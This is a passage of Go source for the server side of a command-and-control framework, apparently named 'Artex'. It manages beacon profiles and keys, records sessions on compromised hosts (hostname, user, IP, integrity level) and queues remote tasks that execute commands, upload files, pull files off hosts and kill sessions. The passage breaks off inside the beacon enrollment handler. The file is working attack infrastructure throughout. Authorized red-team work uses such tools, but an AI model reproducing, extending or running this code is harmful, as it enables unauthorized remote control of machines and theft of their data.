package server

import (
	"context"
	"crypto/rand"
	"crypto/sha256"
	"crypto/subtle"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"
)

const (
	nativeC2MaxBody       = 32 << 20
	nativeC2MaxUploadSize = 20 << 20
	nativeC2MaxOutput     = 8 << 20
)

// nativeProfile is one beacon listener/profile. Beacons enroll with its key.
type nativeProfile struct {
	ID        string `json:"id"`
	Name      string `json:"name"`
	Protocol  string `json:"protocol"`
	Host      string `json:"host"`
	Port      int    `json:"port"`
	BeaconKey string `json:"beacon_key"`
	Sleep     int    `json:"sleep"`
	Jitter    int    `json:"jitter"`
	CreatedAt int64  `json:"created_at"`
	UpdatedAt int64  `json:"updated_at"`
}

type nativeSession struct {
	ID          string         `json:"id"`
	ProfileID   string         `json:"profile_id"`
	Hostname    string         `json:"hostname"`
	Username    string         `json:"username"`
	IP          string         `json:"ip"`
	OS          string         `json:"os"`
	Arch        string         `json:"arch"`
	PID         int            `json:"pid"`
	Integrity   string         `json:"integrity"`
	Status      string         `json:"status"`
	Sleep       int            `json:"sleep"`
	Jitter      int            `json:"jitter"`
	FirstSeen   int64          `json:"first_seen"`
	LastCheckin int64          `json:"last_checkin"`
	TokenHash   string         `json:"token_hash"`
	Metadata    map[string]any `json:"metadata,omitempty"`
}

type nativeTask struct {
	ID           string `json:"id"`
	SessionID    string `json:"session_id"`
	Kind         string `json:"kind"`
	Command      string `json:"command,omitempty"`
	Remote       string `json:"remote,omitempty"`
	Local        string `json:"local,omitempty"`
	Filename     string `json:"filename,omitempty"`
	ContentB64   string `json:"content_b64,omitempty"`
	Status       string `json:"status"`
	Output       string `json:"output,omitempty"`
	ResultB64    string `json:"result_b64,omitempty"`
	ExitCode     *int   `json:"exit_code,omitempty"`
	Error        string `json:"error,omitempty"`
	CreatedAt    int64  `json:"created_at"`
	DispatchedAt int64  `json:"dispatched_at,omitempty"`
	CompletedAt  int64  `json:"completed_at,omitempty"`
}

type nativeWireTask struct {
	ID         string `json:"id"`
	SessionID  string `json:"session_id"`
	Kind       string `json:"kind"`
	Command    string `json:"command,omitempty"`
	Remote     string `json:"remote,omitempty"`
	ContentB64 string `json:"content_b64,omitempty"`
}

type nativeTaskResult struct {
	TaskID      string `json:"task_id"`
	SessionID   string `json:"session_id,omitempty"`
	OK          bool   `json:"ok"`
	Output      string `json:"output,omitempty"`
	ExitCode    *int   `json:"exit_code,omitempty"`
	Error       string `json:"error,omitempty"`
	ContentB64  string `json:"content_b64,omitempty"`
	CompletedAt int64  `json:"completed_at"`
}

type nativeC2State struct {
	Profiles  map[string]*nativeProfile `json:"profiles"`
	Sessions  map[string]*nativeSession `json:"sessions"`
	Tasks     map[string]*nativeTask    `json:"tasks"`
	UpdatedAt int64                     `json:"updated_at"`
}

func newNativeC2State() *nativeC2State {
	return &nativeC2State{
		Profiles: map[string]*nativeProfile{},
		Sessions: map[string]*nativeSession{},
		Tasks:    map[string]*nativeTask{},
	}
}

func isNativeFramework(framework string) bool {
	switch strings.ToLower(strings.TrimSpace(framework)) {
	case "native", "artex", "artex-native", "artex_native", "neuroartex", "artex_beacon", "beacon":
		return true
	}
	return false
}

func nativeRandom(prefix string, n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%s%x", prefix, time.Now().UnixNano())
	}
	return prefix + hex.EncodeToString(b)
}

func hashNativeToken(token string) string {
	sum := sha256.Sum256([]byte(token))
	return hex.EncodeToString(sum[:])
}

func (s *Server) nativeC2Dir() string {
	if p := strings.TrimSpace(os.Getenv("ARTEX_C2_NATIVE_DIR")); p != "" {
		return p
	}
	return filepath.Join(filepath.Dir(s.c2ConfigPath()), "native")
}

func (s *Server) nativeC2Paths() (dir, statePath, tasksDir, resultsDir string) {
	dir = s.nativeC2Dir()
	return dir,
		filepath.Join(dir, "state.json"),
		filepath.Join(dir, "tasks"),
		filepath.Join(dir, "results")
}

func ensureNativeDirs(dir, tasksDir, resultsDir string) error {
	for _, d := range []string{dir, tasksDir, resultsDir} {
		if err := os.MkdirAll(d, 0700); err != nil {
			return err
		}
	}
	return nil
}

func writeJSONAtomic(path string, v any) error {
	dir := filepath.Dir(path)
	if err := os.MkdirAll(dir, 0700); err != nil {
		return err
	}
	data, err := json.MarshalIndent(v, "", "  ")
	if err != nil {
		return err
	}
	tmp, err := os.CreateTemp(dir, ".tmp-*")
	if err != nil {
		return err
	}
	tmpName := tmp.Name()
	if _, err := tmp.Write(data); err != nil {
		tmp.Close()
		os.Remove(tmpName)
		return err
	}
	if err := tmp.Close(); err != nil {
		os.Remove(tmpName)
		return err
	}
	if err := os.Rename(tmpName, path); err != nil {
		os.Remove(tmpName)
		return err
	}
	return nil
}

func (s *Server) loadNativeStateLocked() (*nativeC2State, error) {
	dir, statePath, tasksDir, resultsDir := s.nativeC2Paths()
	if err := ensureNativeDirs(dir, tasksDir, resultsDir); err != nil {
		return nil, err
	}
	data, err := os.ReadFile(statePath)
	if err != nil {
		if os.IsNotExist(err) {
			return newNativeC2State(), nil
		}
		return nil, err
	}
	st := newNativeC2State()
	if len(data) > 0 {
		if err := json.Unmarshal(data, st); err != nil {
			return nil, fmt.Errorf("native c2 state: %w", err)
		}
	}
	if st.Profiles == nil {
		st.Profiles = map[string]*nativeProfile{}
	}
	if st.Sessions == nil {
		st.Sessions = map[string]*nativeSession{}
	}
	if st.Tasks == nil {
		st.Tasks = map[string]*nativeTask{}
	}
	return st, nil
}

func (s *Server) saveNativeStateLocked(st *nativeC2State) error {
	_, statePath, _, _ := s.nativeC2Paths()
	st.UpdatedAt = time.Now().Unix()
	return writeJSONAtomic(statePath, st)
}

func (s *Server) nativeTaskPath(id string) string {
	_, _, tasksDir, _ := s.nativeC2Paths()
	return filepath.Join(tasksDir, id+".json")
}

func (s *Server) nativeResultPath(id string) string {
	_, _, _, resultsDir := s.nativeC2Paths()
	return filepath.Join(resultsDir, id+".json")
}

func (s *Server) syncNativeTasksLocked(st *nativeC2State) {
	_, _, tasksDir, resultsDir := s.nativeC2Paths()
	_ = os.MkdirAll(tasksDir, 0700)
	_ = os.MkdirAll(resultsDir, 0700)

	entries, _ := os.ReadDir(tasksDir)
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(e.Name(), ".json") {
			continue
		}
		id := strings.TrimSuffix(e.Name(), ".json")
		if _, ok := st.Tasks[id]; ok {
			continue
		}
		data, err := os.ReadFile(filepath.Join(tasksDir, e.Name()))
		if err != nil {
			continue
		}
		var wire nativeWireTask
		if err := json.Unmarshal(data, &wire); err != nil || wire.ID == "" || wire.SessionID == "" {
			continue
		}
		info, _ := e.Info()
		created := time.Now().Unix()
		if info != nil {
			created = info.ModTime().Unix()
		}
		task := &nativeTask{
			ID:         wire.ID,
			SessionID:  wire.SessionID,
			Kind:       wire.Kind,
			Command:    wire.Command,
			Remote:     wire.Remote,
			ContentB64: wire.ContentB64,
			Status:     "queued",
			CreatedAt:  created,
		}
		st.Tasks[task.ID] = task
	}

	resEntries, _ := os.ReadDir(resultsDir)
	for _, e := range resEntries {
		if e.IsDir() || !strings.HasSuffix(e.Name(), ".json") {
			continue
		}
		id := strings.TrimSuffix(e.Name(), ".json")
		task, ok := st.Tasks[id]
		if !ok || task.Status == "completed" || task.Status == "failed" {
			continue
		}
		data, err := os.ReadFile(filepath.Join(resultsDir, e.Name()))
		if err != nil {
			continue
		}
		var res nativeTaskResult
		if err := json.Unmarshal(data, &res); err != nil {
			continue
		}
		s.applyNativeResultLocked(st, task, &res)
	}
}

func (s *Server) applyNativeResultLocked(st *nativeC2State, task *nativeTask, res *nativeTaskResult) {
	completed := res.CompletedAt
	if completed == 0 {
		completed = time.Now().Unix()
	}
	task.CompletedAt = completed
	task.Output = res.Output
	task.ExitCode = res.ExitCode
	task.Error = res.Error
	task.ResultB64 = res.ContentB64
	if res.OK {
		task.Status = "completed"
	} else {
		task.Status = "failed"
	}
	if task.Kind == "kill" && res.OK {
		if sess, ok := st.Sessions[task.SessionID]; ok {
			sess.Status = "killed"
		}
	}
}

func (s *Server) readNativeResult(id string) (*nativeTaskResult, error) {
	data, err := os.ReadFile(s.nativeResultPath(id))
	if err != nil {
		return nil, err
	}
	var res nativeTaskResult
	if err := json.Unmarshal(data, &res); err != nil {
		return nil, err
	}
	return &res, nil
}

func (s *Server) nativeProfilePublic(p *nativeProfile) map[string]any {
	if p == nil {
		return nil
	}
	return map[string]any{
		"id":         p.ID,
		"name":       p.Name,
		"protocol":   p.Protocol,
		"host":       p.Host,
		"port":       p.Port,
		"beacon_key": p.BeaconKey,
		"sleep":      p.Sleep,
		"jitter":     p.Jitter,
		"created_at": p.CreatedAt,
		"updated_at": p.UpdatedAt,
	}
}

func (s *Server) nativeSessionPublic(sess *nativeSession) map[string]any {
	if sess == nil {
		return nil
	}
	return map[string]any{
		"id":            sess.ID,
		"framework":     "native",
		"profile_id":    sess.ProfileID,
		"hostname":      sess.Hostname,
		"username":      sess.Username,
		"ip":            sess.IP,
		"os":            sess.OS,
		"arch":          sess.Arch,
		"pid":           sess.PID,
		"integrity":     sess.Integrity,
		"status":        sess.Status,
		"sleep":         sprintfSleep(sess.Sleep, sess.Jitter),
		"sleep_seconds": sess.Sleep,
		"jitter":        sess.Jitter,
		"first_seen":    sess.FirstSeen,
		"last_checkin":  sess.LastCheckin,
		"metadata":      sess.Metadata,
	}
}

func sprintfSleep(sleep, jitter int) string {
	if sleep <= 0 {
		sleep = 5
	}
	if jitter > 0 {
		return fmt.Sprintf("%ds ±%d%%", sleep, jitter)
	}
	return fmt.Sprintf("%ds", sleep)
}

func (s *Server) nativeTaskPublic(t *nativeTask) map[string]any {
	if t == nil {
		return nil
	}
	out := map[string]any{
		"id":            t.ID,
		"session_id":    t.SessionID,
		"kind":          t.Kind,
		"command":       t.Command,
		"remote":        t.Remote,
		"filename":      t.Filename,
		"status":        t.Status,
		"output":        t.Output,
		"exit_code":     t.ExitCode,
		"error":         t.Error,
		"created_at":    t.CreatedAt,
		"dispatched_at": t.DispatchedAt,
		"completed_at":  t.CompletedAt,
		"has_result":    t.ResultB64 != "",
	}
	return out
}

func (s *Server) ensureDefaultNativeProfileLocked(st *nativeC2State) *nativeProfile {
	for _, p := range st.Profiles {
		if p != nil && p.Name == "default" {
			return p
		}
	}
	if len(st.Profiles) > 0 {
		ids := make([]string, 0, len(st.Profiles))
		for id := range st.Profiles {
			ids = append(ids, id)
		}
		sort.Strings(ids)
		return st.Profiles[ids[0]]
	}
	now := time.Now().Unix()
	p := &nativeProfile{
		ID:        nativeRandom("p_", 8),
		Name:      "default",
		Protocol:  "http",
		Host:      "",
		Port:      0,
		BeaconKey: nativeRandom("bk_", 20),
		Sleep:     5,
		Jitter:    10,
		CreatedAt: now,
		UpdatedAt: now,
	}
	st.Profiles[p.ID] = p
	return p
}

func (s *Server) ensureNativeState() error {
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		return err
	}
	if len(st.Profiles) == 0 {
		s.ensureDefaultNativeProfileLocked(st)
		return s.saveNativeStateLocked(st)
	}
	return nil
}

func (s *Server) findC2Entry(name string) (*c2ConfigEntry, error) {
	cfg, err := s.loadC2Config()
	if err != nil {
		return nil, err
	}
	for i := range cfg.Adapters {
		if cfg.Adapters[i].Name == name {
			return &cfg.Adapters[i], nil
		}
	}
	return nil, fmt.Errorf("C2 adapter %q not found", name)
}

func (s *Server) nativeQueueTask(kind, sessionID, command, remote, filename, contentB64 string) (*nativeTask, error) {
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		return nil, err
	}
	s.syncNativeTasksLocked(st)
	sess, ok := st.Sessions[sessionID]
	if !ok {
		return nil, errors.New("unknown session")
	}
	if sess.Status != "active" && kind != "kill" {
		return nil, errors.New("session is not active")
	}
	now := time.Now().UnixNano()
	task := &nativeTask{
		ID:         fmt.Sprintf("t_%d_%s", now, nativeRandom("", 4)),
		SessionID:  sessionID,
		Kind:       kind,
		Command:    command,
		Remote:     remote,
		Filename:   filename,
		ContentB64: contentB64,
		Status:     "queued",
		CreatedAt:  time.Now().Unix(),
	}
	st.Tasks[task.ID] = task
	if err := s.saveNativeStateLocked(st); err != nil {
		return nil, err
	}
	wire := nativeWireTask{
		ID:         task.ID,
		SessionID:  task.SessionID,
		Kind:       task.Kind,
		Command:    task.Command,
		Remote:     task.Remote,
		ContentB64: task.ContentB64,
	}
	if err := writeJSONAtomic(s.nativeTaskPath(task.ID), wire); err != nil {
		return nil, err
	}
	return task, nil
}

func (s *Server) waitNativeResult(ctx context.Context, id string, timeout time.Duration) (*nativeTaskResult, *nativeTask, error) {
	timer := time.NewTimer(timeout)
	defer timer.Stop()
	ticker := time.NewTicker(100 * time.Millisecond)
	defer ticker.Stop()
	for {
		if res, err := s.readNativeResult(id); err == nil {
			s.nativeMu.Lock()
			if st, lerr := s.loadNativeStateLocked(); lerr == nil {
				s.syncNativeTasksLocked(st)
				_ = s.saveNativeStateLocked(st)
				if task, ok := st.Tasks[id]; ok && task.Status != "completed" && task.Status != "failed" {
					s.applyNativeResultLocked(st, task, res)
					_ = s.saveNativeStateLocked(st)
				}
			}
			s.nativeMu.Unlock()
			task, _ := s.nativeTaskByID(id)
			return res, task, nil
		}
		select {
		case <-ctx.Done():
			task, _ := s.nativeTaskByID(id)
			return nil, task, ctx.Err()
		case <-timer.C:
			task, _ := s.nativeTaskByID(id)
			return nil, task, context.DeadlineExceeded
		case <-ticker.C:
		}
	}
}

func (s *Server) nativeTaskByID(id string) (*nativeTask, error) {
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		return nil, err
	}
	s.syncNativeTasksLocked(st)
	t, ok := st.Tasks[id]
	if !ok {
		return nil, errors.New("task not found")
	}
	return t, nil
}

func writeNativeJSON(w http.ResponseWriter, code int, v any) {
	writeJSON(w, code, v)
}

// --- C2 API integration ---

func (s *Server) nxC2Execute(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	var body struct {
		Session string `json:"session"`
		Command string `json:"command"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&body); err != nil {
		writeErr(w, 400, "invalid JSON")
		return
	}
	if strings.TrimSpace(body.Session) == "" || strings.TrimSpace(body.Command) == "" {
		writeErr(w, 400, "session and command are required")
		return
	}
	entry, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	if isNativeFramework(entry.Framework) {
		task, err := s.nativeQueueTask("execute", body.Session, body.Command, "", "", "")
		if err != nil {
			writeErr(w, 400, err.Error())
			return
		}
		res, finalTask, werr := s.waitNativeResult(r.Context(), task.ID, 20*time.Second)
		out := map[string]any{"ok": true, "task": s.nativeTaskPublic(finalTask), "queued": res == nil}
		if res != nil {
			out["result"] = res
		}
		if werr != nil && res == nil {
			out["wait_error"] = werr.Error()
		}
		writeJSON(w, 200, out)
		return
	}
	result, err := s.runC2Action(name, "execute", map[string]any{"session": body.Session, "command": body.Command})
	if err != nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	writeJSON(w, 200, result)
}

func (s *Server) nxC2Generate(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	_, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	var args map[string]any
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&args); err != nil {
		writeErr(w, 400, "invalid JSON")
		return
	}
	delete(args, "save")
	if _, ok := args["host"]; !ok || strings.TrimSpace(fmt.Sprint(args["host"])) == "" {
		writeErr(w, 400, "host is required")
		return
	}
	result, err := s.runC2Action(name, "generate", args)
	if err != nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	if okVal, hasOK := result["ok"].(bool); hasOK && !okVal {
		writeJSON(w, 200, map[string]any{"ok": false, "error": fmt.Sprint(result["error"])})
		return
	}
	if inner, ok := result["result"].(map[string]any); ok {
		out := map[string]any{"ok": true}
		for k, v := range inner {
			out[k] = v
		}
		writeJSON(w, 200, out)
		return
	}
	writeJSON(w, 200, result)
}

func (s *Server) nxC2Upload(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	var body struct {
		Session    string `json:"session"`
		Remote     string `json:"remote"`
		Filename   string `json:"filename"`
		ContentB64 string `json:"content_base64"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, nativeC2MaxBody)).Decode(&body); err != nil {
		writeErr(w, 400, "invalid JSON or upload too large")
		return
	}
	if body.Session == "" || body.Remote == "" || body.ContentB64 == "" {
		writeErr(w, 400, "session, remote and content_base64 are required")
		return
	}
	decoded, err := base64.StdEncoding.DecodeString(body.ContentB64)
	if err != nil {
		writeErr(w, 400, "content_base64 is invalid")
		return
	}
	if len(decoded) > nativeC2MaxUploadSize {
		writeErr(w, 413, "upload exceeds 20 MiB")
		return
	}
	entry, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	if isNativeFramework(entry.Framework) {
		task, err := s.nativeQueueTask("upload", body.Session, "", body.Remote, body.Filename, base64.StdEncoding.EncodeToString(decoded))
		if err != nil {
			writeErr(w, 400, err.Error())
			return
		}
		res, finalTask, werr := s.waitNativeResult(r.Context(), task.ID, 20*time.Second)
		out := map[string]any{"ok": true, "task": s.nativeTaskPublic(finalTask), "queued": res == nil}
		if res != nil {
			out["result"] = res
		}
		if werr != nil && res == nil {
			out["wait_error"] = werr.Error()
		}
		writeJSON(w, 200, out)
		return
	}
	tmpDir := filepath.Join(s.nativeC2Dir(), "tmp")
	if err := os.MkdirAll(tmpDir, 0700); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	f, err := os.CreateTemp(tmpDir, "upload-*")
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	path := f.Name()
	if _, werr := f.Write(decoded); werr != nil {
		f.Close()
		os.Remove(path)
		writeErr(w, 500, werr.Error())
		return
	}
	f.Close()
	defer os.Remove(path)
	result, err := s.runC2Action(name, "upload", map[string]any{"session": body.Session, "local": path, "remote": body.Remote})
	if err != nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	writeJSON(w, 200, result)
}

func (s *Server) nxC2Download(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	var body struct {
		Session string `json:"session"`
		Remote  string `json:"remote"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&body); err != nil {
		writeErr(w, 400, "invalid JSON")
		return
	}
	if body.Session == "" || body.Remote == "" {
		writeErr(w, 400, "session and remote are required")
		return
	}
	entry, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	if isNativeFramework(entry.Framework) {
		task, err := s.nativeQueueTask("download", body.Session, "", body.Remote, "", "")
		if err != nil {
			writeErr(w, 400, err.Error())
			return
		}
		res, finalTask, werr := s.waitNativeResult(r.Context(), task.ID, 20*time.Second)
		out := map[string]any{"ok": true, "task": s.nativeTaskPublic(finalTask), "queued": res == nil}
		if res != nil {
			out["result"] = res
			if res.ContentB64 != "" {
				out["content_base64"] = res.ContentB64
				out["filename"] = filepath.Base(body.Remote)
			}
		}
		if werr != nil && res == nil {
			out["wait_error"] = werr.Error()
		}
		writeJSON(w, 200, out)
		return
	}
	tmpDir := filepath.Join(s.nativeC2Dir(), "tmp")
	if err := os.MkdirAll(tmpDir, 0700); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	f, err := os.CreateTemp(tmpDir, "download-*")
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	path := f.Name()
	f.Close()
	_ = os.Remove(path)
	defer os.Remove(path)
	result, err := s.runC2Action(name, "download", map[string]any{"session": body.Session, "remote": body.Remote, "local": path})
	if err != nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	out := map[string]any{"ok": true, "result": result}
	if data, rerr := os.ReadFile(path); rerr == nil {
		out["content_base64"] = base64.StdEncoding.EncodeToString(data)
		out["filename"] = filepath.Base(body.Remote)
	}
	writeJSON(w, 200, out)
}

func (s *Server) nxC2Kill(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	var body struct {
		Session string `json:"session"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&body); err != nil {
		writeErr(w, 400, "invalid JSON")
		return
	}
	if body.Session == "" {
		writeErr(w, 400, "session is required")
		return
	}
	entry, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	if isNativeFramework(entry.Framework) {
		task, err := s.nativeQueueTask("kill", body.Session, "", "", "", "")
		if err != nil {
			writeErr(w, 400, err.Error())
			return
		}
		res, finalTask, werr := s.waitNativeResult(r.Context(), task.ID, 10*time.Second)
		if res == nil {
			s.nativeMu.Lock()
			st, lerr := s.loadNativeStateLocked()
			if lerr == nil {
				if sess, ok := st.Sessions[body.Session]; ok {
					sess.Status = "killed"
				}
				if t, ok := st.Tasks[task.ID]; ok {
					t.Status = "failed"
					t.Error = "beacon did not acknowledge kill"
				}
				_ = s.saveNativeStateLocked(st)
			}
			s.nativeMu.Unlock()
		}
		out := map[string]any{"ok": true, "task": s.nativeTaskPublic(finalTask), "queued": res == nil}
		if res != nil {
			out["result"] = res
		}
		if werr != nil && res == nil {
			out["wait_error"] = werr.Error()
		}
		writeJSON(w, 200, out)
		return
	}
	result, err := s.runC2Action(name, "kill", map[string]any{"session": body.Session})
	if err != nil {
		writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
		return
	}
	writeJSON(w, 200, result)
}

func (s *Server) nxListNativeTasks(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	entry, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	if !isNativeFramework(entry.Framework) {
		writeJSON(w, 200, map[string]any{"tasks": []any{}})
		return
	}
	sessionID := strings.TrimSpace(r.URL.Query().Get("session"))
	s.nativeMu.Lock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		s.nativeMu.Unlock()
		writeErr(w, 500, err.Error())
		return
	}
	s.syncNativeTasksLocked(st)
	_ = s.saveNativeStateLocked(st)
	tasks := make([]map[string]any, 0, len(st.Tasks))
	for _, t := range st.Tasks {
		if sessionID != "" && t.SessionID != sessionID {
			continue
		}
		tasks = append(tasks, s.nativeTaskPublic(t))
	}
	s.nativeMu.Unlock()
	sort.Slice(tasks, func(i, j int) bool {
		ai, _ := tasks[i]["created_at"].(int64)
		aj, _ := tasks[j]["created_at"].(int64)
		return ai > aj
	})
	writeJSON(w, 200, map[string]any{"tasks": tasks})
}

func (s *Server) nxGetNativeTask(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	entry, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	if !isNativeFramework(entry.Framework) {
		writeErr(w, 400, "task detail is only available for native adapters")
		return
	}
	id := r.PathValue("id")
	task, err := s.nativeTaskByID(id)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	out := map[string]any{"task": s.nativeTaskPublic(task), "content_base64": task.ResultB64}
	writeJSON(w, 200, out)
}

func (s *Server) nxListNativeProfiles(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	entry, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	if !isNativeFramework(entry.Framework) {
		writeErr(w, 400, "profiles are only available for native adapters")
		return
	}
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	profiles := make([]map[string]any, 0, len(st.Profiles))
	for _, p := range st.Profiles {
		profiles = append(profiles, s.nativeProfilePublic(p))
	}
	sort.Slice(profiles, func(i, j int) bool {
		return fmt.Sprint(profiles[i]["name"]) < fmt.Sprint(profiles[j]["name"])
	})
	writeJSON(w, 200, map[string]any{"profiles": profiles})
}

func (s *Server) nxSaveNativeProfile(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	entry, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	if !isNativeFramework(entry.Framework) {
		writeErr(w, 400, "profiles are only available for native adapters")
		return
	}
	var body struct {
		ID       string `json:"id"`
		Name     string `json:"name"`
		Protocol string `json:"protocol"`
		Host     string `json:"host"`
		Port     int    `json:"port"`
		Sleep    int    `json:"sleep"`
		Jitter   int    `json:"jitter"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&body); err != nil {
		writeErr(w, 400, "invalid JSON")
		return
	}
	body.Name = strings.TrimSpace(body.Name)
	if body.Name == "" {
		writeErr(w, 400, "name is required")
		return
	}
	body.Protocol = strings.ToLower(strings.TrimSpace(body.Protocol))
	if body.Protocol == "" {
		body.Protocol = "http"
	}
	if body.Protocol != "http" && body.Protocol != "https" {
		writeErr(w, 400, "protocol must be http or https")
		return
	}
	if body.Port < 0 || body.Port > 65535 {
		writeErr(w, 400, "port must be 0..65535")
		return
	}
	if body.Sleep <= 0 {
		body.Sleep = 5
	}
	if body.Sleep > 3600 {
		writeErr(w, 400, "sleep must be <= 3600 seconds")
		return
	}
	if body.Jitter < 0 {
		body.Jitter = 0
	}
	if body.Jitter > 90 {
		writeErr(w, 400, "jitter must be 0..90")
		return
	}
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	now := time.Now().Unix()
	var profile *nativeProfile
	if body.ID != "" {
		existing, ok := st.Profiles[body.ID]
		if !ok {
			writeErr(w, 404, "profile not found")
			return
		}
		profile = existing
	} else {
		profile = &nativeProfile{
			ID:        nativeRandom("p_", 8),
			BeaconKey: nativeRandom("bk_", 20),
			CreatedAt: now,
		}
		st.Profiles[profile.ID] = profile
	}
	profile.Name = body.Name
	profile.Protocol = body.Protocol
	profile.Host = strings.TrimSpace(body.Host)
	profile.Port = body.Port
	profile.Sleep = body.Sleep
	profile.Jitter = body.Jitter
	profile.UpdatedAt = now
	if err := s.saveNativeStateLocked(st); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true, "profile": s.nativeProfilePublic(profile)})
}

func (s *Server) nxDeleteNativeProfile(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	entry, err := s.findC2Entry(name)
	if err != nil {
		writeErr(w, 404, err.Error())
		return
	}
	if !isNativeFramework(entry.Framework) {
		writeErr(w, 400, "profiles are only available for native adapters")
		return
	}
	id := r.PathValue("id")
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	if _, ok := st.Profiles[id]; !ok {
		writeErr(w, 404, "profile not found")
		return
	}
	delete(st.Profiles, id)
	if err := s.saveNativeStateLocked(st); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"ok": true})
}

// --- Beacon protocol (public, bearer-authenticated) ---

func nativeBearer(r *http.Request) string {
	if a := strings.TrimSpace(r.Header.Get("Authorization")); a != "" {
		parts := strings.SplitN(a, " ", 2)
		if len(parts) == 2 && strings.EqualFold(parts[0], "bearer") {
			return strings.TrimSpace(parts[1])
		}
	}
	for _, h := range []string{"X-Artex-Beacon-Key", "X-ARTEX-C2-Token"} {
		if v := strings.TrimSpace(r.Header.Get(h)); v != "" {
			return v
		}
	}
	return ""
}

func constantTimeEqual(a, b string) bool {
	if len(a) == 0 || len(b) == 0 || len(a) != len(b) {
		return false
	}
	return subtle.ConstantTimeCompare([]byte(a), []byte(b)) == 1
}

func truncateNativeField(s string, max int) string {
	if len(s) <= max {
		return s
	}
	return s[:max]
}

func (s *Server) nxBeaconEnroll(w http.ResponseWriter, r *http.Request) {
	key := nativeBearer(r)
	if key == "" {
		writeErr(w, 401, "beacon key is required")
		return
	}
	var body struct {
		ProfileID string         `json:"profile_id"`
		Name      string         `json:"name"`
		Hostname  string         `json:"hostname"`
		Username  string         `json:"username"`
		IP        string         `json:"ip"`
		OS        string         `json:"os"`
		Arch      string         `json:"arch"`
		PID       int            `json:"pid"`
		Integrity string         `json:"integrity"`
		Metadata  map[string]any `json:"metadata"`
	}
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 1<<20)).Decode(&body); err != nil {
		writeErr(w, 400, "invalid JSON")
		return
	}
	s.nativeMu.Lock()
	defer s.nativeMu.Unlock()
	st, err := s.loadNativeStateLocked()
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	var profile *nativeProfile
	if strings.TrimSpace(body.ProfileID) != "" {
		p, ok := st.Profiles[body.ProfileID]
		if !ok || !constantTimeEqual(p.BeaconKey, key) {
			writeErr(w, 401, "invalid beacon key")
			return
		}
		profile = p
	} else {
		ids := make([]string, 0, len(st.Profiles))
		for id := range st.Profiles {
			ids = append(ids, id)
		}
		sort.Strings(ids)
		for _, id := range ids {
			if p := st.Profiles[id]; p != nil && constantTimeEqual(p.BeaconKey, key) {
				profile = p
				break
			}
		}
	}
	if profile == nil {
		writeErr(w, 401, "invalid beacon key")
		return
	}
	now := time.Now().Unix()
	sess := &nativeSession{
		ID:          nativeRandom("s_", 12),
		ProfileID:   profile.ID,
